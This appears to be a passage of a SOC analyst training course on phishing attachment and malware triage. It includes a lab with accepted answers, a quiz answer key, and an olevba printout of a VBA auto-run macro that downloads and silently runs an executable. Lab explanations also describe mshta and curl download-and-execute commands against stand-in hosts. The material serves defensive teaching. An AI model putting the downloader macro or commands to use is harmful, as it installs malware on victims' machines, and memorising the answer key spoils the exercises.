<p>Files downloaded from the internet or saved from email get the <strong>Mark of the Web</strong> (MotW), a <code>Zone.Identifier</code> alternate data stream that tells Windows and Office the file came from outside. Since 2022, Office blocks VBA macros in files that carry MotW by default. Attackers responded by moving to file types that avoided or dropped the mark, or that do not need macros at all.</p>
<table>
<tr><th>File type</th><th>Why attackers use it</th><th>What to check</th></tr>
<tr><td>Macro documents (.docm, .xlsm, legacy .doc/.xls)</td><td>Still work where users enable content or MotW is lost.</td><td>Auto-run procedures, shell calls, download URLs (olevba).</td></tr>
<tr><td>ISO, IMG, VHD disk images</td><td>A container that hides the inner file from some gateways. Older Windows versions did not pass MotW to files inside a mounted image; Microsoft fixed that in late 2022.</td><td>List the contents (7-Zip). Usually an LNK plus hidden files.</td></tr>
<tr><td>Password-protected ZIP or 7z</td><td>The gateway cannot scan inside; the password is in the email body.</td><td>Open in the sandbox with the password from the email.</td></tr>
<tr><td>LNK shortcuts</td><td>A shortcut can run any command line and show any icon, such as a PDF or Edge icon.</td><td>Target path, arguments, icon, and the machine ID of the attacker's build system.</td></tr>
<tr><td>OneNote (.one)</td><td>Embedded files hidden under a "Double-click to view" picture. Microsoft began blocking dangerous embedded file types in 2023.</td><td>List embedded objects and their types.</td></tr>
<tr><td>HTML, HTM, SVG</td><td>Opens in the browser: a local fake sign-in form, or HTML smuggling. SVG images can carry script too.</td><td>Form <code>action</code> targets, Base64 blobs, <code>atob</code>, <code>download</code> names.</td></tr>
<tr><td>PDF</td><td>Links, buttons and QR codes to phishing pages. Embedded JavaScript is rarer.</td><td>pdfid keywords (<code>/URI</code>, <code>/JS</code>, <code>/OpenAction</code>, <code>/Launch</code>, <code>/EmbeddedFile</code>) and images with QR codes.</td></tr>
</table>

<h4>Office macros and oletools</h4>
<p>Legacy Office files (.doc, .xls) are OLE compound files, a small file system with storages and streams; they start with the bytes <code>D0 CF 11 E0</code>. Modern files (.docx, .docm, .xlsm) are ZIP archives (they start with <code>PK</code>) full of XML, and the macros sit in a single OLE file inside called <code>vbaProject.bin</code>. Only the "m" variants (.docm, .xlsm) can hold macros, but attackers sometimes rename a .doc to .docx or .rtf to confuse users and filters.</p>
<p>Macros start themselves through auto-run procedure names: <code>AutoOpen</code> and <code>Document_Open</code> in Word, <code>Auto_Open</code> and <code>Workbook_Open</code> in Excel. Excel 4.0 (XLM) macros are an older macro language stored in sheet cells, still abused. Remote template injection adds an external relationship that loads a macro template from a URL when the document opens.</p>
<p><strong>oletools</strong> (a free Python toolkit, preinstalled on REMnux) is the standard triage set:</p>
<ul>
<li><code>oleid file</code>: a quick indicator table: file format, encryption, VBA macros, XLM macros, external relationships.</li>
<li><code>olevba file</code>: extracts VBA source and flags keywords by type: <strong>AutoExec</strong> (runs by itself), <strong>Suspicious</strong> (shell, download, obfuscation), <strong>IOC</strong> (URLs, IPs, file names). <code>--decode</code> shows decoded strings and <code>--deobf</code> attempts to deobfuscate.</li>
<li><code>mraptor file</code>: a quick verdict based on whether the macro auto-runs (A), writes files (W) and executes something (X).</li>
<li><code>oledump.py</code> (Didier Stevens, a separate tool) lists OLE streams and marks those with macros with <code>M</code>.</li>
</ul>
<pre class="data">olevba 0.60.2 on Python 3.11.6 - http://decalage.info/python/oletools
===============================================================================
FILE: Price_Update.xlsm
Type: OpenXML
-------------------------------------------------------------------------------
VBA MACRO ThisWorkbook.cls
in file: xl/vbaProject.bin - OLE stream: 'VBA/ThisWorkbook'
- - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - -
Private Sub Workbook_Open()
    URLDownloadToFile 0, "http://203.0.113.250/u.bin", Environ("TEMP") &amp; "\\u.exe", 0, 0
    Shell Environ("TEMP") &amp; "\\u.exe", vbHide
End Sub
+----------+--------------------+---------------------------------------------+
|Type      |Keyword             |Description                                  |
+----------+--------------------+---------------------------------------------+
|AutoExec  |Workbook_Open       |Runs when the Excel Workbook is opened       |
|Suspicious|Environ             |May read system environment variables        |
|Suspicious|Shell               |May run an executable file or a system       |
|          |                    |command                                      |
|Suspicious|vbHide              |May run an executable file or a system       |
|          |                    |command                                      |
|Suspicious|URLDownloadToFile   |May download files from the Internet         |
|IOC       |http://203.0.113.250|URL                                          |
|          |/u.bin              |                                             |
|IOC       |u.exe               |Executable file name                         |
|IOC       |203.0.113.250       |IPv4 address                                 |
+----------+--------------------+---------------------------------------------+</pre>
<p>Read it as a story: when the workbook opens (AutoExec), it downloads a file from a raw IP into the temp folder and runs it hidden. That is a downloader, and the IOCs table hands you the URL, IP and file name. Real samples hide strings with <code>Chr()</code> codes, string concatenation, <code>StrReverse</code> or Base64; olevba flags those as Suspicious so you know to decode them, and CyberChef's <strong>From Decimal</strong> turns <code>Chr()</code> codes back into text.</p>

<h4>Other attachment tools</h4>
<ul>
<li><strong>pdfid</strong> and <strong>pdf-parser</strong> (Didier Stevens) count and extract risky PDF keywords.</li>
<li><strong>7-Zip</strong> lists and extracts ISO, IMG and archive contents without mounting them.</li>
<li><strong>LECmd</strong> (Eric Zimmerman, Windows) and <strong>lnkparse</strong> (LnkParse3, Linux) parse LNK files: target, arguments, icon, and the tracker block with the attacker's machine name and MAC address, which can link separate campaigns.</li>
<li><strong>onedump</strong> (Didier Stevens) lists files embedded in OneNote documents.</li>
<li><strong>pdfimages</strong> extracts the images from a PDF, and <strong>zbarimg</strong> decodes any QR code in an image, so you read the URL without pointing a phone at it.</li>
<li><strong>CyberChef</strong> (built into this course): From Base64, From Decimal, URL Decode, Detect File Type and the rest of the decoding recipes.</li>
</ul>

<h4>Worked example: one link, start to finish</h4>
<p>Alex Novak (<code>anovak</code>, Engineering) reports an email titled "Revised drawing for pump housing 4410" with a button labeled <strong>View shared drawing</strong>. Here is how a senior analyst works it.</p>
<ol>
<li><strong>Get the real link, not the label.</strong> In the raw HTML body the button is an anchor whose visible text says "sharepoint" but whose <code>href</code> is <code>hxxps://go.link-short[.]test/x7</code>. The text a user sees and the address it opens are independent; always read the href.</li>
<li><strong>Unwrap the gateway.</strong> If the email gateway rewrites links for click-time checking, the href you see is the gateway's wrapper with the original URL URL-encoded inside a parameter. Decode it (URL Decode in CyberChef) to recover the original.</li>
<li><strong>Scan it unlisted.</strong> The report shows three hops: the shortener, a compromised small-business site, and a final page on <code>cad-viewer-share.test</code>, registered two days ago with a certificate issued yesterday. The screenshot is a Microsoft sign-in page with Kestrel's logo, and the form posts to the same host.</li>
<li><strong>Pivot.</strong> The landing IP hosts four other new domains with names like <code>kestrel-drawings.test</code>. Add them all to the IOC list. Search the proxy logs for every hop's domain and the mail trace for the shortener URL and the sender.</li>
<li><strong>Decide and record.</strong> Verdict: malicious, credential phishing, likely an AiTM kit given the live tenant branding. Severity depends on what the searches show: P3 if nobody clicked, higher if anyone did. The compromised small-business site is a victim, so block the exact path, not the whole domain, and note it for notification.</li>
</ol>
<p>Notice that the analyst never opened the link on a Kestrel workstation, and that the IOC list grew from one URL to a shortener, a compromised site, five domains and an IP. That growth is normal: the first indicator is a door into the attacker's infrastructure.</p>

<h4>Extracting IOCs</h4>
<p>By the end of an email investigation you should have a defanged list of: sender addresses and domains, sending IPs, every URL and domain in the redirect chain, landing-page IPs, attachment names and SHA-256 hashes, second-stage download URLs, and anything the payload drops or contacts. Each one becomes a block (gateway, proxy, EDR) and a search (mail trace, proxy, DNS, EDR) to find who else was touched.</p>
<div class="callout"><strong>Exam tip:</strong> Know which control a technique gets around. QR codes get around URL scanning, AiTM gets around non-phishing-resistant MFA, consent phishing gets around password resets, HTML smuggling gets around gateway file inspection, and password-protected archives get around attachment scanning.</div>
` },
      lab: {
        title: 'Six URLs and six attachments on the analysis VM',
        intro: `<p>Tuesday 2027-02-16. The gateway's detonation queue and the report mailbox produced six URLs (U1-U6) and six attachments (A1-A6) from messages sent to Kestrel users over the last two days, including the quarantined macro document from KST-6102 (A1) and the QR code PDF from KST-6105 (A5). They are on <strong>KST-SANDBOX-01</strong>, the SOC's isolated analysis VM: the attachments as the gateway exported them, and the URL scanner's reports for U1-U6. Open a shell there, take each item apart with the analysis tools, and decode what you find in CyberChef. Decide what each item does, which ones are malicious, and pull out every IOC.</p>`,
        tools: [
          { id: 'terminal', scenario: 'w06-attachments', label: 'Open a shell on KST-SANDBOX-01' },
          { id: 'decoder', scenario: 'w06-obfuscated', label: 'Open CyberChef' }
        ],
        data: `<h4>Items in today's case folder</h4>
<table>
<tr><th>Item</th><th>File or source</th><th>Recipient</th></tr>
<tr><td>A1</td><td>Remittance_INV-55120.docm (quarantined, KST-6102)</td><td>dlang</td></tr>
<tr><td>A2</td><td>Statement_Feb.html</td><td>kpatel</td></tr>
<tr><td>A3</td><td>Shipping_Docs_0215.iso</td><td>nsanders</td></tr>
<tr><td>A4</td><td>Payment_Advice.one</td><td>tcarter</td></tr>
<tr><td>A5</td><td>Purchase_Order_7781.pdf (KST-6105)</td><td>mreyes</td></tr>
<tr><td>A6</td><td>Q1_Price_List.xlsx (from the real Coldwater domain)</td><td>mreyes</td></tr>
<tr><td>U1-U6</td><td>Scan reports in <code>~/case-0216/urls</code>; U2 is whatever the A5 QR code decodes to</td><td>various</td></tr>
</table>`,
        steps: [
          { text: 'Open the shell on KST-SANDBOX-01. Read README.txt, check every attachment against the gateway\'s hashes with sha256sum -c hashes-gateway.txt, and run file on all six. Note any file whose extension does not match its real type.', min: 5 },
          { text: 'Read the URL reports in urls/. For each URL, record the final registered domain, the number of hops and a verdict. Decode the U1 fragment and the U6 target parameter in CyberChef (tasks 1, 2 and 5) and read the U3 scope (task 4).', min: 12 },
          { text: 'A1 and A6: run oleid, then olevba (try --deobf). Decode the Chr() codes in CyberChef or read the deobfuscated string (tasks 6 and 7).', min: 7 },
          { text: 'A2: read the script with cat and grep. What does the browser build and save (task 8)?', min: 4 },
          { text: 'A3: list the ISO with 7z l, extract it with 7z x into ~/work, and parse the shortcut with lnkparse (task 9).', min: 5 },
          { text: 'A4: list the embedded objects with onedump and dump the hidden one (task 10). Compare with what plain strings shows.', min: 4 },
          { text: 'A5: run pdfid, extract the image with pdfimages into ~/work and decode it with zbarimg (task 3). Decode the punycode host in CyberChef (Fang URL, Extract domains, From Punycode) and compare it with kestrelmfg.example letter by letter.', min: 5 },
          { text: 'Build a defanged IOC table with CyberChef (Extract URLs, Defang URL): every malicious domain, URL, IP, file name and hash, with the item it came from.', min: 8 }
        ],
        tasks: [
          { q: 'U1: what is the registered domain of the page where the redirect chain ends?', accept: ['auth-verify.test', 'auth-verify[.]test'], hint: 'cat urls/U1.txt. Read the final host from the right; everything left of the registered domain is a subdomain the attacker chose.', explain: 'The final host is login.kestrelmfg.example.auth-verify.test. The registered domain is auth-verify.test (created 2027-02-13); "login.kestrelmfg.example." is just a subdomain label meant to look like Kestrel. Block auth-verify.test, plus the two redirect hops mailtrack-cdn.test and docview-share.test.' },
          { q: 'U1: which Kestrel user was the link built for? (account or email)', accept: ['mreyes', 'mreyes@kestrelmfg.example', 'kestrel\\mreyes'], hint: 'The fragment after # is Base64. In CyberChef, load the U1 sample, keep only the part after # (Regular expression #(.*)$ with List capture groups) and add From Base64.', explain: 'bXJleWVzQGtlc3RyZWxtZmcuZXhhbXBsZQ== decodes to mreyes@kestrelmfg.example. The kit uses it to pre-fill the user name. Because it is in the fragment, it never reached the server and would not appear in proxy logs. It is also why the scan had to be unlisted.' },
          { q: 'A5: extract the image from the PDF and decode the QR code. What host does it point to? (type it as decoded, in its xn-- form)', accept: ['xn--kestrlmfg-k0h.example', 'xn--kestrlmfg-k0h[.]example', 'https://xn--kestrlmfg-k0h.example/sso/approve'], hint: 'pdfimages -all attachments/A5_Purchase_Order_7781.pdf ~/work/po, then zbarimg ~/work/po-000.png.', explain: 'The QR code holds https://xn--kestrlmfg-k0h.example/sso/approve, which is U2. From Punycode in CyberChef shows kestrеlmfg.example, where the sixth letter is a Cyrillic е, a homoglyph of Kestrel\'s own domain. pdfid found no /URI, /JS or /OpenAction because the URL is pixels, not text, and the user is told to scan it with a phone, which takes the visit outside Kestrel\'s proxy and EDR.' },
          { q: 'U3: which requested scope lets the app keep getting new access tokens after the user closes the browser?', accept: ['offline_access', 'offline access'], hint: 'cat urls/U3.txt and read the scope parameter (URL Decode in CyberChef turns %20 into spaces). The consent screen calls it "Maintain access to data you have given it access to".', explain: 'offline_access gives the app a refresh token, so it can keep reading mail and files for as long as the consent stands. A password reset does not remove it. Response: revoke the consent, disable or remove the app\'s service principal in Entra ID, and review its sign-in and mail access logs.' },
          { q: 'U6: the first hop is on a legitimate domain. Which domain is being abused as an open redirect?', accept: ['fprairiebank.example', 'www.fprairiebank.example', 'fprairiebank[.]example', 'www.fprairiebank[.]example'], hint: 'In CyberChef, load the U6 sample, add Fang URL and Parse URI: which host serves /redirect?target=?', explain: 'www.fprairiebank.example has an open redirect: /redirect?target= forwards to any URL. The attacker uses the bank\'s good reputation for the visible link, and the URL-decoded target (https://fprairie-secure.test/login) is the real phishing page. Block fprairie-secure.test, not the bank, and tell the bank about the open redirect.' },
          { q: 'A1: which procedure makes the macro run by itself?', accept: ['Document_Open', 'document_open', 'Document_Open()'], hint: 'olevba attachments/A1_Remittance_INV-55120.docm and read the AutoExec row.', explain: 'Document_Open runs when the Word document opens (once macros are enabled). oleid only says "VBA Macros: Yes, suspicious"; olevba shows the code and flags it as AutoExec.' },
          { q: 'A1: decode the Chr() codes. Which Windows program does the macro launch?', accept: ['mshta', 'mshta.exe'], hint: 'CyberChef: From Decimal (delimiter Auto) on the A1 sample, or olevba --deobf.', explain: '109 115 104 116 97 are the character codes for m s h t a. The macro runs "mshta http://officecdn-sync.test/r/inv.hta", so mshta.exe fetches and executes a remote HTML Application (T1218.005 System Binary Proxy Execution: Mshta). The Chr() trick hides the word mshta from simple keyword scanning.' },
          { q: 'A2: what file name does the HTML smuggling script save to the user\'s computer?', accept: ['Statement_Feb_2027.zip', 'statement_feb_2027.zip'], hint: 'grep download attachments/A2_Statement_Feb.html', explain: 'The script Base64-decodes an embedded blob (UEsDB at the start is the Base64 of the ZIP header "PK"), wraps it in a Blob, and clicks a hidden link with download="Statement_Feb_2027.zip". The gateway only ever saw an HTML file; the ZIP was assembled in the browser.' },
          { q: 'A3: from which host does the shortcut download its next stage?', accept: ['dl.cargo-docs.test', 'cargo-docs.test', 'dl.cargo-docs[.]test', 'cargo-docs[.]test'], hint: '7z x attachments/A3_Shipping_Docs_0215.iso -o/home/analyst/work/a3, then lnkparse on the .lnk and read Command line arguments.', explain: 'The LNK runs cmd.exe /c curl to download https://dl.cargo-docs.test/iv.exe to %TEMP%\\InvoiceViewer.exe and starts it. The Edge icon makes the shortcut look like a document that opens in the browser, and plain strings misses the arguments because a Unicode LNK stores them as UTF-16. InvoiceViewer.exe is tomorrow\'s sample.' },
          { q: 'A4: what file extension does the hidden OneNote object have?', accept: ['cmd', '.cmd'], hint: 'onedump attachments/A4_Payment_Advice.one lists the embedded objects and their names.', explain: 'Object 2 is Open_Payment.cmd, a batch script hidden under a "Double-click to view" picture. Double-clicking runs it, and it uses PowerShell to download a DLL and run it with rundll32 (onedump -s 2 -d shows the script).' }
        ]
      },
      check: { questions: [
        { q: 'A user reports a link whose host is login.kestrelmfg.example.secure-docs.test. Which domain should the analyst block?', options: ['kestrelmfg.example', 'secure-docs.test', 'login.kestrelmfg.example', 'example.secure-docs'], answer: 1, explain: 'The registered domain is read from the right: secure-docs.test. Everything to its left is a subdomain the attacker controls. Blocking kestrelmfg.example would block Kestrel itself.' },
        { q: 'Users completed MFA push prompts on a phishing page, and the attacker then accessed their mailboxes without any further MFA. Which control would MOST likely have prevented this?', options: ['Longer passwords', 'SMS one-time codes instead of push', 'FIDO2 security keys or passkeys', 'Blocking the phishing domain after the fact'], answer: 2, explain: 'This is an AiTM kit that steals the session cookie. Push, SMS and codes can all be relayed through the proxy. FIDO2 and passkeys are bound to the real site\'s origin and will not complete on the attacker\'s domain.' },
        { q: 'A user granted an unverified app the Mail.Read and offline_access permissions after clicking a link. The help desk reset the user\'s password. What is the remaining risk?', options: ['None; the password reset invalidates every token and every consent tied to the account', 'The user\'s MFA method was removed and must be re-registered first', 'The phishing domain can now send mail as the user through the gateway', 'The app still holds a refresh token and can keep reading mail until consent is revoked'], answer: 3, explain: 'OAuth consent phishing grants the attacker\'s app its own tokens. A password reset does not remove the consent grant. Revoke the consent, remove the app, and review what it accessed.' },
        { q: 'Why do phishing kits often place the victim\'s email address in the URL fragment (after #)?', options: ['Browsers never send the fragment, so it stays out of logs but page script can read it', 'Fragments are encrypted by TLS, while query strings are sent in clear text', 'Email gateways cannot decode Base64, so the address passes keyword filters', 'Browsers send the fragment only to the final page, never to redirect hops'], answer: 0, explain: 'Browsers keep the fragment client-side. The kit\'s JavaScript reads it to pre-fill the user name, but it never appears in requests, so proxy logs and server logs do not show it.' },
        { q: 'An HTML attachment contains a long Base64 string, a call to atob(), a Blob object, and an anchor with a download attribute. What technique is this?', options: ['HTML smuggling', 'Cross-site scripting', 'Typosquatting', 'Remote template injection'], answer: 0, explain: 'HTML smuggling (T1027.006) builds the payload inside the browser from encoded data, so the gateway only inspects an HTML file.' },
        { q: 'olevba reports an AutoExec keyword Workbook_Open and a Suspicious keyword URLDownloadToFile. What does this combination indicate?', options: ['The workbook is encrypted and needs a password from the sender before the macro can run', 'The workbook holds only Excel 4.0 macros, which olevba cannot decode', 'The workbook loads a remote template that contains the real macro', 'It downloads a file from the internet when opened, if macros are allowed to run'], answer: 3, explain: 'Workbook_Open runs automatically when the workbook opens; URLDownloadToFile downloads a file. Together they describe a downloader macro.' },
        { q: 'An email contains a PDF with no links, no JavaScript, and no embedded files, but its only image is a QR code with the text "scan to sign." Why might this phishing succeed where a link would be blocked?', options: ['Gateways cannot open PDF attachments, so the file is never scanned at all', 'QR codes always use HTTPS, which hides the full destination URL from the web proxy\'s logs', 'The URL is an image, so link scanning misses it, and it is opened on a personal phone', 'Mobile browsers block password managers, so users type the password by hand'], answer: 2, explain: 'QR phishing hides the URL from link rewriting and scanning, and moves the click to an unmanaged device without the proxy or EDR.' },
        { q: 'An analyst wants to know where a shortened link leads without rendering the page on a corporate workstation. What is the BEST approach?', options: ['Click it in a private browser window, so that no cookies, history or downloads are kept', 'Submit it as an unlisted scan, or request headers from an isolated analysis host', 'Forward it to the user\'s manager to confirm whether it was expected', 'Open it on a phone connected to the guest Wi-Fi instead of the LAN'], answer: 1, explain: 'Scanners and an isolated analysis host keep Kestrel\'s IP and endpoints out of it. Unlisted keeps any victim data in the URL private. A private browser window still runs on a corporate host from Kestrel\'s egress IP.' },
        { q: 'A proxy log shows a visit to xn--kstrelmfg-g0h.example. What should the analyst suspect first?', options: ['An internationalized (punycode) domain that may be a homoglyph of kestrelmfg.example', 'A corrupted log entry caused by the proxy failing to parse a Unicode host name correctly', 'A Kestrel subdomain that the CDN rewrote into an internal form', 'DNS over HTTPS traffic that the proxy logged with an encoded name'], answer: 0, explain: 'xn-- marks punycode. Decoded, it is kеstrelmfg.example with a Cyrillic letter that looks like a Latin e: a homoglyph of Kestrel\'s own domain.' },
        { q: 'Why did attackers shift from macro documents to ISO and LNK attachments around 2022?', options: ['Antivirus engines cannot scan LNK files, so shortcuts always reach the user', 'Office blocked macros in files with the Mark of the Web, and files inside ISOs did not inherit the mark', 'ISO files compress better than Office documents, so they slip under most gateways\' attachment size limits', 'Email gateways stopped scanning ZIP files after a change in the SMTP standard'], answer: 1, explain: 'Microsoft\'s default macro block relies on the Mark of the Web. Container formats were used to strip that mark from the inner file until Windows was patched in late 2022.' }
      ] },
      submit: {
        prompt: 'Write the IOC section of a phishing report for today\'s twelve items. Give a defanged table of every malicious domain, URL, IP, file name and SHA-256, the item each came from, and the block point (gateway, proxy, DNS, EDR) you recommend. Then explain in a short paragraph why U3 and U4 received "No classification" from the scanner and why you still treat them as malicious, and list which items you judged benign and why.',
        minWords: 200,
        rubric: ['All IOCs are defanged and traced to their source item', 'Each IOC has a sensible block point', 'Explains the scanner blind spots for U3 (real Microsoft URL, consent) and U4 (CAPTCHA gate)', 'Correctly identifies U5 and A6 as benign with evidence', 'Does not recommend blocking legitimate domains (fprairiebank.example, login.microsoftonline.com)']
      }
    },
    {
      n: 3,
      title: 'Malware triage basics',
      summary: 'Static and dynamic triage of a commodity info-stealer; write a YARA rule.',
      learn: { html: `
<p>Yesterday's ISO attachment (A3) dropped <code>InvoiceViewer.exe</code>. When a SOC analyst gets a suspicious file, the job is <strong>triage</strong>, not full reverse engineering. In 30 to 60 minutes you want answers to five questions: Is it malicious? What can it do? What did it do on our host? What indicators let us find it elsewhere? How do we detect it next time? Static analysis (looking at the file without running it) and dynamic analysis (running it in a controlled place and watching) answer those together.</p>

<h4>Handle samples safely</h4>
<ul>
<li><strong>Never on your workstation or the corporate network.</strong> Use an isolated analysis VM. <strong>FLARE VM</strong> is a free install script from Mandiant that turns a Windows VM into an analysis box with PEStudio, FLOSS, capa, Process Monitor, x64dbg and more. <strong>REMnux</strong> is a free Linux distribution with oletools, YARA, pdfid, and INetSim.</li>
<li><strong>Fake the internet.</strong> Run the VM host-only, with INetSim (REMnux) or FakeNet-NG (FLARE VM) answering DNS and HTTP so the malware thinks it is online and you see what it asks for.</li>
<li><strong>Snapshot first</strong> and revert after every run.</li>
<li><strong>Store and move samples in a password-protected ZIP</strong>; the community convention for the password is <code>infected</code>. Rename extensions (<code>.exe</code> to <code>.ex_</code>) so nobody double-clicks.</li>
<li><strong>Look up the hash before uploading the file.</strong> Uploading to a public sandbox or multi-scanner makes the file available to others, including the attacker who watches for their own samples, and it may contain victim names or internal data. Searching the hash reveals nothing.</li>
</ul>

<h4>Hashes and fingerprints</h4>
<table>
<tr><th>Fingerprint</th><th>What it is</th><th>Use</th></tr>
<tr><td>MD5 (32 hex), SHA-1 (40 hex), SHA-256 (64 hex)</td><td>Cryptographic hashes of the whole file. One changed byte changes the hash completely.</td><td>Exact identity. Use SHA-256 in reports and blocks; MD5 and SHA-1 have known collisions.</td></tr>
<tr><td>imphash</td><td>MD5 of the PE file's import table (DLL and function names in order).</td><td>Groups samples built from the same source even when the hash differs.</td></tr>
<tr><td>ssdeep, TLSH</td><td>Fuzzy (similarity) hashes.</td><td>Finds near-identical variants: "92% similar to a known sample."</td></tr>
</table>
<p>On Windows: <code>Get-FileHash -Algorithm SHA256 .\\sample.ex_</code>. On Linux: <code>sha256sum sample.ex_</code>. A new hash only means a new file, not new malware: attackers often recompile or append a byte to every download so hash blocklists miss them, which is why behavior and YARA rules matter.</p>

<h4>What kind of file is it?</h4>
<p>Extensions lie; the first bytes (the <strong>magic number</strong>) do not.</p>
<table>
<tr><th>First bytes (hex)</th><th>As text</th><th>File type</th></tr>
<tr><td>4D 5A</td><td>MZ</td><td>Windows PE executable or DLL</td></tr>
<tr><td>7F 45 4C 46</td><td>.ELF</td><td>Linux executable</td></tr>
<tr><td>25 50 44 46</td><td>%PDF</td><td>PDF</td></tr>
<tr><td>50 4B 03 04</td><td>PK</td><td>ZIP, and anything built on ZIP: .docx, .xlsm, .jar</td></tr>
<tr><td>D0 CF 11 E0</td><td></td><td>OLE compound file: legacy .doc, .xls, .msi</td></tr>
<tr><td>4C 00 00 00</td><td>L</td><td>Windows shortcut (.lnk)</td></tr>
</table>
<p>The Linux <code>file</code> command reads magic numbers. <strong>Detect It Easy</strong> (DIE) goes further and names the compiler, linker and packer.</p>

<h4>PE file basics</h4>
<p>Windows executables and DLLs use the Portable Executable (PE) format:</p>
<ul>
<li><strong>DOS header:</strong> starts with <code>MZ</code>; the field at offset 0x3C points to the PE header.</li>
<li><strong>PE signature and file header:</strong> <code>PE\\0\\0</code>, the target machine (x86 or x64), number of sections, the compile <strong>TimeDateStamp</strong>, and flags such as "this is a DLL." The timestamp can be forged or zeroed, so treat it as a hint. Some compilers write fixed values; older Delphi builds, for example, show 1992.</li>
<li><strong>Optional header:</strong> entry point address, image base, and subsystem (GUI or console).</li>
<li><strong>Section table:</strong> <code>.text</code> (code), <code>.rdata</code> (read-only data, the import table), <code>.data</code> (variables), <code>.rsrc</code> (icons, version info, and sometimes an embedded payload), <code>.reloc</code> (relocations). Each section has a <em>virtual size</em> (in memory) and <em>raw size</em> (on disk), permissions, and an <strong>entropy</strong> value.</li>
</ul>
<p>Entropy measures randomness from 0 to 8 bits per byte. Normal code sits around 5 to 6.5. Compressed or encrypted data approaches 8. A section above about 7.2 holds compressed or encrypted content. A section that is writable <em>and</em> executable, or that is huge in memory but empty on disk, is a packing sign.</p>

<h4>Imports tell you capabilities</h4>
<p>The import table lists the Windows API functions the program calls by name. Individually most are harmless; combinations reveal intent.</p>
<table>
<tr><th>Capability</th><th>Typical imports</th></tr>
<tr><td>Process injection</td><td>OpenProcess, VirtualAllocEx, WriteProcessMemory, CreateRemoteThread, QueueUserAPC, NtUnmapViewOfSection (hollowing)</td></tr>
<tr><td>Persistence</td><td>RegCreateKeyExW, RegSetValueExW (Run keys), CreateServiceW</td></tr>
<tr><td>Networking</td><td>InternetOpenW, HttpSendRequestW (WinINet), WinHttpOpen (WinHTTP), URLDownloadToFileW, WSAStartup and connect (sockets)</td></tr>
<tr><td>Credential and secret theft</td><td>CryptUnprotectData (decrypts data protected with Windows DPAPI, such as a browser's master key), BCryptDecrypt (AES decryption, used for modern browser password stores)</td></tr>
<tr><td>Anti-analysis</td><td>IsDebuggerPresent, CheckRemoteDebuggerPresent, GetTickCount and QueryPerformanceCounter (timing checks), long Sleep calls</td></tr>
<tr><td>Spying</td><td>SetWindowsHookExW, GetAsyncKeyState (keylogging), BitBlt (screenshots), OpenClipboard</td></tr>
<tr><td>Hiding imports</td><td>Only LoadLibraryA and GetProcAddress: the program resolves everything else at run time, typical of packed or obfuscated code</td></tr>
</table>
<p>Mandiant's free tool <strong>capa</strong> automates this: it reads a file and reports capabilities in plain words ("persist via Run registry key", "decrypt data using DPAPI") with ATT&amp;CK IDs.</p>

<h4>Packing</h4>
<p>A <strong>packer</strong> compresses or encrypts the real program and wraps it in a small stub that unpacks it in memory at run time. Packing shrinks files and, more importantly for attackers, hides strings and imports from static analysis and signatures. Signs of packing:</p>
<ul>
<li>Very few imports, often just LoadLibraryA, GetProcAddress, VirtualProtect and VirtualAlloc.</li>
<li>One or more sections with entropy near 8.</li>
<li>Packer section names: <code>UPX0</code>/<code>UPX1</code> (UPX), <code>.aspack</code>, <code>.MPRESS1</code>.</li>
<li>A section with a large virtual size and a raw size of zero: space reserved for the unpacked code.</li>
<li>Almost no readable strings.</li>
</ul>
<p>UPX is a legitimate open-source packer and reverses with <code>upx -d</code>. Custom packers need the program to unpack itself in a debugger or sandbox, then a memory dump. That is Tier 3 work; at Tier 1 you note "packed with an unknown packer" and lean on dynamic analysis.</p>

<h4>Strings and FLOSS</h4>
<p>Readable strings are the fastest way to guess what a file does. <code>strings -n 6 sample.ex_</code> on Linux prints ASCII runs of six characters or more; add <code>-e l</code> for UTF-16LE. Windows programs store many strings as UTF-16LE ("wide": each character followed by a zero byte), so always check both. Look for:</p>
<ul>
<li>URLs, domains, IPs, user agents, and Base64 blobs that decode to them.</li>
<li>File paths and registry keys, especially Run keys and browser profile paths.</li>
<li>Mutex names (a named object malware creates so only one copy runs), useful for detection.</li>
<li>SQL queries against browser databases, wallet file names, commands.</li>
<li>PDB paths such as <code>C:\\Users\\dev\\source\\repos\\x\\Release\\x.pdb</code> left by the compiler; they can reveal the developer's user name and project.</li>
</ul>
<p><strong>FLOSS</strong> (FLARE Obfuscated String Solver, from Mandiant) finds what <code>strings</code> misses. Its output has sections: <strong>static strings</strong> (plain ASCII and UTF-16LE), <strong>stack strings</strong> (built one character at a time on the stack at run time), <strong>tight strings</strong> (a variant built in tight loops), and <strong>decoded strings</strong> (produced by emulating the program's own decoding functions). A string that only appears as a stack or decoded string was deliberately hidden, which itself is a signal.</p>

<h4>PEStudio</h4>
<p>PEStudio (Windows, free edition available) gathers static triage in one view: hashes, imphash, file type, compiler, sections with entropy, imports flagged against its list of suspicious functions, strings flagged by category, resources, the version info, and whether the file is signed. Its <strong>indicators</strong> view sorts the findings by severity. It can look up the file's hash online, which sends only the hash. Use it as the first stop on FLARE VM, then confirm with the specialist tools.</p>

<h4>Dynamic analysis in a sandbox</h4>
<p>Automated sandboxes (ANY.RUN, Joe Sandbox, Hybrid Analysis, Triage, and the open-source CAPE) run the sample in a monitored VM and produce a report. On FLARE VM you can do the same by hand with Process Monitor, Process Explorer, Regshot (registry before and after) and Wireshark with FakeNet-NG. The report sections that matter:</p>
<table>
<tr><th>Section</th><th>What you learn</th></tr>
<tr><td>Process tree</td><td>What the sample launched: copies of itself, cmd.exe, PowerShell, injected system processes.</td></tr>
<tr><td>Network</td><td>DNS lookups, HTTP requests and TLS server names, IPs and ports: the command-and-control (C2) and exfiltration channel.</td></tr>
<tr><td>Files</td><td>Files created, read, modified and deleted. Dropped copies are host IOCs.</td></tr>
<tr><td>Registry</td><td>Keys and values written, especially persistence.</td></tr>
<tr><td>Mutexes</td><td>Names useful for host detection.</td></tr>
<tr><td>Signatures</td><td>Behavior rules that fired, usually with ATT&amp;CK IDs.</td></tr>
</table>
<p>Malware fights sandboxes. It sleeps for minutes, checks for virtualization artifacts (VirtualBox or VMware processes and drivers, MAC address prefixes, low CPU or memory), looks for analysis tools by process name, waits for mouse movement, or only runs in certain countries. A quiet sandbox run does not mean a clean file. Check the static findings for those checks and, if needed, run it again with a longer timeout or interactively.</p>

<h4>Persistence locations to know</h4>
<table>
<tr><th>Location</th><th>ATT&amp;CK</th></tr>
<tr><td><code>HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run</code> (and <code>HKLM</code>, and <code>RunOnce</code>)</td><td>T1547.001 Registry Run Keys / Startup Folder</td></tr>
